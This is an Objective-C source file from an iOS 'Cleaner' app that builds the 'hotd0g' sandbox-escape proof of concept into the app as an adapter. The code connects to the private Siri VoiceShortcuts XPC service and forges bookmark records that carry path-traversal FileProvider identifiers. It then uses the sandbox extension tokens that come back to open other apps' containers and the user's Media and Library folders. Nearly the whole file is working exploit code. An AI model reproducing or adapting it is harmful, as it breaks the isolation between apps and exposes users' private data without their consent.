//
//  CLHotd0gAdapter.m
//  Cleaner
//
//  Isolated adapter for the hotd0g (siriactionsd / PhotosFileProvider / LocalStorage)
//  sandbox-access mechanism by Simon Münch (lostfnm), GPL-3.0-or-later.
//
//  Original hotd0g PoC copyright (C) 2026 Simon Münch (lostfnm), GPL-3.0-or-later.
//

#import "CLHotd0gAdapter.h"
#import "CLGrant.h"
#import <dlfcn.h>
#import <errno.h>
#import <fcntl.h>
#import <objc/message.h>
#import <sys/stat.h>
#import <unistd.h>

extern int64_t sandbox_extension_consume(const char *token);
extern int sandbox_extension_release(int64_t handle);

@class FPSandboxingURLWrapper;

@protocol CLHDVoiceShortcuts <NSObject>
- (void)getVoiceShortcutsWithCompletion:(void (^)(NSArray *shortcuts, NSError *error))completion;
- (void)resolveBookmarkData:(NSData *)data
                 completion:(void (^)(FPSandboxingURLWrapper *wrapper, NSData *bookmark, NSError *error))completion;
@end

static NSLock *hd_lock(void)
{
    static NSLock *lock;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ lock = [NSLock new]; });
    return lock;
}

static id gHDConn = nil;
static id<CLHDVoiceShortcuts> gHDProxy = nil;
static BOOL gHDConnectAttempted = NO;
static BOOL gHDConnectSucceeded = NO;
static BOOL gHDFrameworksLoaded = NO;

static NSString *hd_norm_private_path(NSString *path)
{
    if (!path.length) return @"";
    NSString *std = [path stringByStandardizingPath];
    if ([std hasPrefix:@"/var/"]) return [@"/private" stringByAppendingString:std];
    return std;
}

static BOOL hd_path_in_allowed_scope(NSString *canonical)
{
    NSArray<NSString *> *allowedRoots = @[
        @"/private/var/mobile/Containers",
        @"/private/var/mobile/Media",
        @"/private/var/mobile/Library",
    ];
    BOOL underAllowed = NO;
    for (NSString *root in allowedRoots) {
        if ([canonical isEqualToString:root] || [canonical hasPrefix:[root stringByAppendingString:@"/"]]) {
            underAllowed = YES;
            break;
        }
    }
    if (!underAllowed) return NO;

    NSArray<NSString *> *excluded = @[
        @"/private/var/mobile/Library/Keychains",
        @"/private/var/mobile/Library/TCC",
        @"/private/var/mobile/Library/Health",
    ];
    for (NSString *ex in excluded) {
        if ([canonical isEqualToString:ex] || [canonical hasPrefix:[ex stringByAppendingString:@"/"]]) {
            return NO;
        }
    }
    return YES;
}

BOOL cl_hotd0g_os_in_range(void)
{
    NSOperatingSystemVersion v = NSProcessInfo.processInfo.operatingSystemVersion;
    if (v.majorVersion < 15 || v.majorVersion > 27) return NO;
    if (v.majorVersion == 27 && v.minorVersion > 3) return NO;
    return YES;
}

static BOOL hd_load_frameworks(void)
{
    if (gHDFrameworksLoaded) return YES;
    const char *paths[] = {
        "/System/Library/PrivateFrameworks/VoiceShortcuts.framework/VoiceShortcuts",
        "/System/Library/PrivateFrameworks/LinkServices.framework/LinkServices",
        "/System/Library/PrivateFrameworks/LinkMetadata.framework/LinkMetadata",
        "/System/Library/PrivateFrameworks/WorkflowKit.framework/WorkflowKit",
        "/System/Library/Frameworks/FileProvider.framework/FileProvider",
    };
    for (size_t i = 0; i < sizeof(paths) / sizeof(paths[0]); i++) {
        (void)dlopen(paths[i], RTLD_NOW);
    }
    gHDFrameworksLoaded = (NSClassFromString(@"FPSandboxingURLWrapper") != Nil &&
                           NSClassFromString(@"NSXPCConnection") != Nil &&
                           NSClassFromString(@"NSXPCInterface") != Nil);
    return gHDFrameworksLoaded;
}

static BOOL hd_connect_internal(BOOL forceRefresh)
{
    NSLock *lock = hd_lock();
    [lock lock];
    if (gHDProxy && gHDConn && !forceRefresh) {
        BOOL ok = gHDConnectSucceeded;
        [lock unlock];
        return ok;
    }
    if (gHDConnectAttempted && !forceRefresh) {
        BOOL ok = gHDConnectSucceeded;
        [lock unlock];
        return ok;
    }

    gHDConnectAttempted = YES;
    gHDConnectSucceeded = NO;
    gHDProxy = nil;
    gHDConn = nil;

    if (!cl_hotd0g_os_in_range() || !hd_load_frameworks()) {
        [lock unlock];
        return NO;
    }

    Class connCls = NSClassFromString(@"NSXPCConnection");
    Class ifaceCls = NSClassFromString(@"NSXPCInterface");
    if (!connCls || !ifaceCls) {
        [lock unlock];
        return NO;
    }

    id connAlloc = ((id (*)(id, SEL))objc_msgSend)(connCls, @selector(alloc));
    SEL initSel = NSSelectorFromString(@"initWithMachServiceName:options:");
    if (![connAlloc respondsToSelector:initSel]) {
        [lock unlock];
        return NO;
    }
    id conn = ((id (*)(id, SEL, NSString *, NSUInteger))objc_msgSend)(
        connAlloc, initSel, @"com.apple.siri.VoiceShortcuts.xpc", 0);
    if (!conn) {
        [lock unlock];
        return NO;
    }

    Protocol *realProto = NSProtocolFromString(@"VCVoiceShortcutManagerXPCInterface");
    Protocol *targetProto = realProto ?: @protocol(CLHDVoiceShortcuts);
    SEL ifaceSel = NSSelectorFromString(@"interfaceWithProtocol:");
    id iface = ((id (*)(id, SEL, Protocol *))objc_msgSend)(ifaceCls, ifaceSel, targetProto);
    if (!iface) {
        [lock unlock];
        return NO;
    }

    ((void (*)(id, SEL, id))objc_msgSend)(conn, NSSelectorFromString(@"setRemoteObjectInterface:"), iface);
    ((void (*)(id, SEL, void (^)(void)))objc_msgSend)(conn, NSSelectorFromString(@"setInterruptionHandler:"), ^{
        cl_log(@"hotd0g: VoiceShortcuts XPC interrupted");
    });
    ((void (*)(id, SEL, void (^)(void)))objc_msgSend)(conn, NSSelectorFromString(@"setInvalidationHandler:"), ^{
        cl_log(@"hotd0g: VoiceShortcuts XPC invalidated");
    });
    ((void (*)(id, SEL))objc_msgSend)(conn, NSSelectorFromString(@"resume"));

    id<CLHDVoiceShortcuts> proxy = ((id (*)(id, SEL, void (^)(NSError *)))objc_msgSend)(
        conn, NSSelectorFromString(@"remoteObjectProxyWithErrorHandler:"), ^(NSError *e) {
            cl_log(@"hotd0g: proxy error %@ %ld", e.domain, (long)e.code);
        });
    if (!proxy) {
        [lock unlock];
        return NO;
    }

    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    __block BOOL replied = NO;
    [proxy getVoiceShortcutsWithCompletion:^(NSArray *__unused shortcuts, NSError *__unused error) {
        replied = YES;
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(4 * NSEC_PER_SEC))) != 0 || !replied) {
        cl_log(@"hotd0g: control getVoiceShortcuts timed out");
        [lock unlock];
        return NO;
    }

    gHDConn = conn;
    gHDProxy = proxy;
    gHDConnectSucceeded = YES;
    [lock unlock];
    cl_log(@"hotd0g: connected to com.apple.siri.VoiceShortcuts.xpc (realProtocol=%d)", realProto != nil);
    return YES;
}

#pragma mark - Bookmark Record Forging

static uint32_t hd_bm_read32(NSData *d, NSUInteger off, BOOL *ok)
{
    if (off + 4 > d.length) { *ok = NO; return 0; }
    uint32_t v = 0;
    [d getBytes:&v range:NSMakeRange(off, 4)];
    return OSSwapLittleToHostInt32(v);
}

static uint32_t hd_bm_key_offset(NSData *bm, NSUInteger hdr, uint32_t key)
{
    BOOL ok = YES;
    uint32_t tocOff = hd_bm_read32(bm, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t next = hd_bm_read32(bm, t + 12, &ok);
        uint32_t count = hd_bm_read32(bm, t + 16, &ok);
        if (!ok || count > 256) break;
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = hd_bm_read32(bm, e, &ok);
            uint32_t o = hd_bm_read32(bm, e + 4, &ok);
            if (!ok) break;
            if (k == key) return o;
        }
        tocOff = next;
    }
    return UINT32_MAX;
}

static NSData *hd_bm_record_for(NSData *bm, uint32_t key)
{
    BOOL ok = YES;
    uint32_t hdr = hd_bm_read32(bm, 12, &ok);
    if (!ok) return nil;
    uint32_t off = hd_bm_key_offset(bm, hdr, key);
    if (off == UINT32_MAX) return nil;
    NSUInteger base = hdr + off;
    uint32_t len = hd_bm_read32(bm, base, &ok);
    (void)hd_bm_read32(bm, base + 4, &ok);
    if (!ok || base + 8 + len > bm.length) return nil;
    return [bm subdataWithRange:NSMakeRange(base + 8, len)];
}

static uint32_t hd_bm_append(NSMutableData *body, uint32_t type, const void *data, uint32_t len)
{
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    uint32_t off = (uint32_t)body.length;
    uint32_t l = OSSwapHostToLittleInt32(len);
    uint32_t t = OSSwapHostToLittleInt32(type);
    [body appendBytes:&l length:4];
    [body appendBytes:&t length:4];
    if (len) [body appendBytes:data length:len];
    while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
    return off;
}

static uint32_t hd_bm_emit(NSData *src, NSUInteger hdr, uint32_t oldOff,
                           NSMutableData *body, NSMutableDictionary *memo,
                           uint32_t leafOldOff, NSData *leafReplacement,
                           uint32_t leafType, BOOL *bad)
{
    if (*bad) return 0;
    if (oldOff == leafOldOff && leafReplacement) {
        return hd_bm_append(body, leafType, leafReplacement.bytes, (uint32_t)leafReplacement.length);
    }
    NSNumber *seen = memo[@(oldOff)];
    if (seen) return seen.unsignedIntValue;

    BOOL ok = YES;
    NSUInteger base = hdr + oldOff;
    uint32_t len = hd_bm_read32(src, base, &ok);
    uint32_t type = hd_bm_read32(src, base + 4, &ok);
    if (!ok || base + 8 + len > src.length) { *bad = YES; return 0; }

    uint32_t newOff;
    if (type == 0x0601) {
        NSMutableArray *children = [NSMutableArray array];
        for (uint32_t i = 0; i + 4 <= len; i += 4) {
            uint32_t c = hd_bm_read32(src, base + 8 + i, &ok);
            if (!ok) { *bad = YES; return 0; }
            [children addObject:@(hd_bm_emit(src, hdr, c, body, memo, leafOldOff, leafReplacement, leafType, bad))];
            if (*bad) return 0;
        }
        NSMutableData *offs = [NSMutableData data];
        for (NSNumber *n in children) {
            uint32_t v = OSSwapHostToLittleInt32(n.unsignedIntValue);
            [offs appendBytes:&v length:4];
        }
        newOff = hd_bm_append(body, 0x0601, offs.bytes, (uint32_t)offs.length);
    } else {
        newOff = hd_bm_append(body, type, (const uint8_t *)src.bytes + base + 8, len);
    }
    memo[@(oldOff)] = @(newOff);
    return newOff;
}

static NSData *hd_bm_rebuild_with_key(NSData *src, uint32_t key, NSData *newRec, uint32_t newType)
{
    BOOL ok = YES;
    uint32_t hdr = hd_bm_read32(src, 12, &ok);
    if (!ok || hdr < 16 || hdr > src.length) return nil;
    uint32_t targetOff = hd_bm_key_offset(src, hdr, key);
    if (targetOff == UINT32_MAX && !newRec) return nil;

    NSMutableArray *tocIDs = [NSMutableArray array];
    NSMutableArray *tocEntries = [NSMutableArray array];
    uint32_t tocOff = hd_bm_read32(src, hdr, &ok);
    int guard = 0;
    while (tocOff && ok && guard++ < 8) {
        NSUInteger t = hdr + tocOff;
        uint32_t tid = hd_bm_read32(src, t + 8, &ok);
        uint32_t next = hd_bm_read32(src, t + 12, &ok);
        uint32_t count = hd_bm_read32(src, t + 16, &ok);
        if (!ok || count > 256) return nil;
        NSMutableArray *ents = [NSMutableArray array];
        for (uint32_t i = 0; i < count; i++) {
            NSUInteger e = t + 20 + i * 12;
            uint32_t k = hd_bm_read32(src, e, &ok);
            uint32_t o = hd_bm_read32(src, e + 4, &ok);
            if (!ok) return nil;
            [ents addObject:@[@(k), @(o)]];
        }
        [tocIDs addObject:@(tid)];
        [tocEntries addObject:ents];
        tocOff = next;
    }
    if (!tocIDs.count) return nil;
    if (targetOff == UINT32_MAX && newRec) {
        NSMutableArray *primary = tocEntries[0];
        if (primary.count >= 256) return nil;
        [primary addObject:@[@(key), @(UINT32_MAX)]];
    }

    NSMutableData *body = [NSMutableData data];
    uint32_t zero = 0;
    [body appendBytes:&zero length:4];
    NSMutableDictionary *memo = [NSMutableDictionary dictionary];
    BOOL bad = NO;
    NSMutableArray *newEntries = [NSMutableArray array];
    for (NSArray *ents in tocEntries) {
        NSMutableArray *ne = [NSMutableArray array];
        for (NSArray *kv in ents) {
            uint32_t k = [kv[0] unsignedIntValue];
            uint32_t o = [kv[1] unsignedIntValue];
            uint32_t n = hd_bm_emit(src, hdr, o, body, memo,
                                    newRec ? targetOff : UINT32_MAX, newRec, newType, &bad);
            if (bad) return nil;
            [ne addObject:@[@(k), @(n)]];
        }
        [newEntries addObject:ne];
    }

    NSMutableArray *tocOffsets = [NSMutableArray array];
    for (NSUInteger i = 0; i < newEntries.count; i++) {
        while (body.length % 4) { uint8_t z = 0; [body appendBytes:&z length:1]; }
        [tocOffsets addObject:@(body.length)];
        NSArray *ne = newEntries[i];
        uint32_t count = (uint32_t)ne.count;
        uint32_t size = 20 + count * 12 - 8;
        uint32_t magic = 0xfffffffe;
        uint32_t tid = [tocIDs[i] unsignedIntValue];
        uint32_t next = 0;
        uint32_t v = 0;
        v = OSSwapHostToLittleInt32(size);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(magic); [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(tid);   [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(next);  [body appendBytes:&v length:4];
        v = OSSwapHostToLittleInt32(count); [body appendBytes:&v length:4];
        for (NSArray *kv in ne) {
            v = OSSwapHostToLittleInt32([kv[0] unsignedIntValue]); [body appendBytes:&v length:4];
            v = OSSwapHostToLittleInt32([kv[1] unsignedIntValue]); [body appendBytes:&v length:4];
            v = 0; [body appendBytes:&v length:4];
        }
    }
    for (NSUInteger i = 0; i + 1 < tocOffsets.count; i++) {
        uint32_t nextOff = OSSwapHostToLittleInt32([tocOffsets[i + 1] unsignedIntValue]);
        [body replaceBytesInRange:NSMakeRange([tocOffsets[i] unsignedIntValue] + 12, 4)
                        withBytes:&nextOff length:4];
    }
    uint32_t firstTOC = OSSwapHostToLittleInt32([tocOffsets[0] unsignedIntValue]);
    [body replaceBytesInRange:NSMakeRange(0, 4) withBytes:&firstTOC length:4];

    NSMutableData *outBM = [NSMutableData dataWithBytes:src.bytes length:hdr];
    [outBM appendData:body];
    uint32_t total = OSSwapHostToLittleInt32((uint32_t)outBM.length);
    [outBM replaceBytesInRange:NSMakeRange(4, 4) withBytes:&total length:4];
    return outBM;
}

static int64_t hd_resolve_and_consume(NSData *bm, NSString **resolvedPathOut, NSString **errorOut)
{
    if (!bm.length || !gHDProxy) return -1;
    __block NSData *scope = nil;
    __block NSString *resolved = nil;
    __block NSString *errText = nil;
    dispatch_semaphore_t sem = dispatch_semaphore_create(0);
    [gHDProxy resolveBookmarkData:bm completion:^(FPSandboxingURLWrapper *w, NSData *__unused bookmark, NSError *error) {
        id wo = (id)w;
        if (wo) {
            @try {
                scope = [wo valueForKey:@"scope"];
                resolved = [[wo valueForKey:@"url"] path];
            } @catch (NSException *ex) {
                errText = ex.reason;
            }
        }
        if (error) errText = error.localizedDescription ?: [NSString stringWithFormat:@"%@ %ld", error.domain, (long)error.code];
        dispatch_semaphore_signal(sem);
    }];
    if (dispatch_semaphore_wait(sem, dispatch_time(DISPATCH_TIME_NOW, (int64_t)(6 * NSEC_PER_SEC))) != 0) {
        if (errorOut) *errorOut = @"VoiceShortcuts XPC 超时";
        return -1;
    }
    if (!scope.length) {
        if (errorOut) *errorOut = errText ?: @"未返回沙盒扩展 token";
        return -1;
    }
    NSMutableData *z = [scope mutableCopy];
    char nul = 0;
    [z appendBytes:&nul length:1];
    int64_t handle = sandbox_extension_consume((const char *)z.bytes);
    if (handle < 0) {
        if (errorOut) *errorOut = @"sandbox_extension_consume 失败";
        return -1;
    }
    if (resolvedPathOut) *resolvedPathOut = hd_norm_private_path(resolved);
    return handle;
}

static BOOL hd_fp_carrier(NSData **outBM, NSString **outBlob)
{
    static NSData *bm = nil;
    static NSString *blob = nil;
    static BOOL attempted = NO;
    static NSLock *carrierLock = nil;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ carrierLock = [NSLock new]; });

    [carrierLock lock];
    if (attempted) {
        BOOL ok = (bm != nil && blob != nil);
        if (ok) {
            if (outBM) *outBM = bm;
            if (outBlob) *outBlob = blob;
        }
        [carrierLock unlock];
        return ok;
    }
    attempted = YES;

    NSString *docsPath = @"/private/var/mobile/Library/Mobile Documents";
    NSURL *docsURL = [NSURL fileURLWithPath:docsPath];
    NSError *docsErr = nil;
    NSData *docsBM = [docsURL bookmarkDataWithOptions:0 includingResourceValuesForKeys:nil relativeToURL:nil error:&docsErr];
    int64_t docsHandle = -1;
    if (docsBM.length) {
        NSString *resolveErr = nil;
        docsHandle = hd_resolve_and_consume(docsBM, NULL, &resolveErr);
        if (docsHandle < 0) {
            cl_log(@"hotd0g: Mobile Documents resolve failed: %@", resolveErr ?: @"unknown");
        }
    } else {
        cl_log(@"hotd0g: Mobile Documents bookmark failed: %@", docsErr.localizedDescription ?: @"unstatable");
    }

    NSString *icloudPath = @"/private/var/mobile/Library/Mobile Documents/com~apple~CloudDocs";
    NSURL *icloudURL = [NSURL fileURLWithPath:icloudPath];
    NSError *icloudErr = nil;
    NSData *carrier = [icloudURL bookmarkDataWithOptions:0 includingResourceValuesForKeys:nil relativeToURL:nil error:&icloudErr];
    if (!carrier.length) {
        cl_log(@"hotd0g: CloudDocs carrier bookmark failed: %@", icloudErr.localizedDescription ?: @"missing");
    }
    NSData *rec = carrier.length ? hd_bm_record_for(carrier, 0x2070) : nil;
    NSString *fpid = rec.length ? [[NSString alloc] initWithData:rec encoding:NSUTF8StringEncoding] : nil;
    NSArray *parts = [fpid componentsSeparatedByString:@"/"];
    if (parts.count >= 4) {
        bm = carrier;
        blob = parts[1];
    } else if (docsHandle >= 0) {
        (void)sandbox_extension_release(docsHandle);
    }
    BOOL ok = (bm != nil && blob != nil);
    if (ok) {
        if (outBM) *outBM = bm;
        if (outBlob) *outBlob = blob;
    }
    [carrierLock unlock];
    return ok;
}

CLHotd0gProbeStatus cl_hotd0g_probe(BOOL forceRefresh)
{
    CLHotd0gProbeStatus status = {0};
    status.osInRange = cl_hotd0g_os_in_range();
    if (!status.osInRange) return status;
    status.frameworksLoaded = hd_load_frameworks();
    if (!status.frameworksLoaded) return status;
    status.xpcConnected = hd_connect_internal(forceRefresh);
    if (!status.xpcConnected) return status;
    status.carrierReady = hd_fp_carrier(NULL, NULL);
    return status;
}

BOOL cl_hotd0g_is_available(void)
{
    CLHotd0gProbeStatus s = cl_hotd0g_probe(NO);
    return s.osInRange && s.frameworksLoaded && s.xpcConnected && s.carrierReady;
}

NSString *cl_hotd0g_status_summary(void)
{
    CLHotd0gProbeStatus s = cl_hotd0g_probe(NO);
    if (!s.osInRange) return @"系统版本不在范围 (iOS 15.0–27.3)";
    if (!s.frameworksLoaded) return @"VoiceShortcuts / FileProvider 框架不可用";
    if (!s.xpcConnected) return @"VoiceShortcuts XPC 连接失败";
    if (!s.carrierReady) return @"CloudDocs 载体书签不可用";
    return @"可用 (iOS 15.0–27.3)";
}

static BOOL hd_verify_open(NSString *path)
{
    int fd = open(path.fileSystemRepresentation, O_RDONLY | O_NOFOLLOW | O_NONBLOCK | O_CLOEXEC);
    if (fd >= 0) { close(fd); return YES; }
    return errno != EPERM;
}

int64_t cl_hotd0g_grant_path(NSString *path, NSString **errorOut)
{
    NSString *canonical = hd_norm_private_path(path);
    if (!hd_path_in_allowed_scope(canonical)) {
        if (errorOut) *errorOut = @"路径不在 hotd0g 允许的移动用户数据范围内";
        return -1;
    }
    if (!hd_connect_internal(NO)) {
        if (errorOut) *errorOut = @"VoiceShortcuts XPC 不可用";
        return -1;
    }

    // Route 1: PhotosFileProvider traversal for /Media and /Containers (works even when lstat is denied).
    NSString *mediaRoot = @"/private/var/mobile/Media";
    NSString *containersRoot = @"/private/var/mobile/Containers";
    NSString *item = nil;
    if ([canonical isEqualToString:mediaRoot] || [canonical hasPrefix:[mediaRoot stringByAppendingString:@"/"]]) {
        item = @"../../../../../Media";
        if (canonical.length > mediaRoot.length) {
            item = [item stringByAppendingString:[canonical substringFromIndex:mediaRoot.length]];
        }
    } else if ([canonical isEqualToString:containersRoot] || [canonical hasPrefix:[containersRoot stringByAppendingString:@"/"]]) {
        item = canonical.length > containersRoot.length
            ? [@"../../../../" stringByAppendingString:[canonical substringFromIndex:containersRoot.length + 1]]
            : @"../../../../";
    }

    if (item.length) {
        NSData *carrier = nil;
        NSString *blob = nil;
        if (hd_fp_carrier(&carrier, &blob)) {
            NSString *fpid = [NSString stringWithFormat:@"fp:/%@/com.apple.mobileslideshow.PhotosFileProvider//%@", blob, item];
            NSData *forged = hd_bm_rebuild_with_key(carrier, 0x2070, [fpid dataUsingEncoding:NSUTF8StringEncoding], 0x0101);
            if (forged) {
                NSString *resolved = nil;
                int64_t h = hd_resolve_and_consume(forged, &resolved, errorOut);
                if (h >= 0) {
                    if ([resolved isEqualToString:canonical] && hd_verify_open(canonical)) {
                        return h;
                    }
                    (void)sandbox_extension_release(h);
                }
            }
        }
    }

    // Route 2: Direct bookmark resolution (when target is stat'able).
    struct stat st;
    if (lstat(canonical.fileSystemRepresentation, &st) == 0) {
        NSData *bm = [[NSURL fileURLWithPath:canonical] bookmarkDataWithOptions:0
                                                 includingResourceValuesForKeys:nil
                                                                  relativeToURL:nil
                                                                          error:nil];
        if (bm.length) {
            int64_t h = hd_resolve_and_consume(bm, NULL, errorOut);
            if (h >= 0) {
                if (hd_verify_open(canonical)) return h;
                (void)sandbox_extension_release(h);
            }
        }

        // Route 3: LocalStorage fid=<inode> route for /private/var/mobile/Library and stat'able inodes.
        NSData *carrier = nil;
        NSString *blob = nil;
        if (st.st_ino > 0 && hd_fp_carrier(&carrier, &blob)) {
            NSString *fpid = [NSString stringWithFormat:@"fp:/%@/com.apple.FileProvider.LocalStorage//fid=%llu",
                              blob, (unsigned long long)st.st_ino];
            NSData *forged = hd_bm_rebuild_with_key(carrier, 0x2070, [fpid dataUsingEncoding:NSUTF8StringEncoding], 0x0101);
            if (forged) {
                int64_t h = hd_resolve_and_consume(forged, NULL, errorOut);
                if (h >= 0) {
                    if (hd_verify_open(canonical)) return h;
                    (void)sandbox_extension_release(h);
                }
            }
        }
    }

    if (errorOut && !*errorOut) *errorOut = @"hotd0g 无法获取该路径的访问令牌";
    return -1;
}
